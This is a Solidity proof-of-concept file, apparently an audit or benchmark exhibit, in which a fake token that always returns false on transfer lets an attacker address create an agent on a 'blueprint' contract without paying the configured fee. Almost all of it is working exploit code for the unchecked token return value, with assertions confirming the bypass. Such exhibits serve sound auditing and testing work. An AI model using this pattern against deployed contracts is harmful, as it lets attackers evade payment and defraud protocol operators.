// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FalseReturnToken_9015_L06_r1 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return false; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return false; }
}

contract Exploit_9015_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        FalseReturnToken_9015_L06_r1 token = new FalseReturnToken_9015_L06_r1();
        address tokenAddr = address(token);
        uint256 largeCost = 1e30;

        // Owner configures the false-returning token with a very large create-agent cost
        blueprint.addPaymentAddress(tokenAddr);
        blueprint.setCreateAgentTokenCost(tokenAddr, largeCost);

        address attacker = address(0xBEEF);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
        _measureToken(tokenAddr);
        _impact("token_decimals", 18);
        _impact("cond_false_return_token", 1);

        bytes32 projectId = keccak256("max-cost-bypass");
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            address(0),
            "url",
            tokenAddr
        );

        assertTrue(requestID != bytes32(0), "agent creation should succeed without payment");
        assertEq(token.balanceOf(feeWallet), 0, "fee wallet should not receive tokens");
    }
}
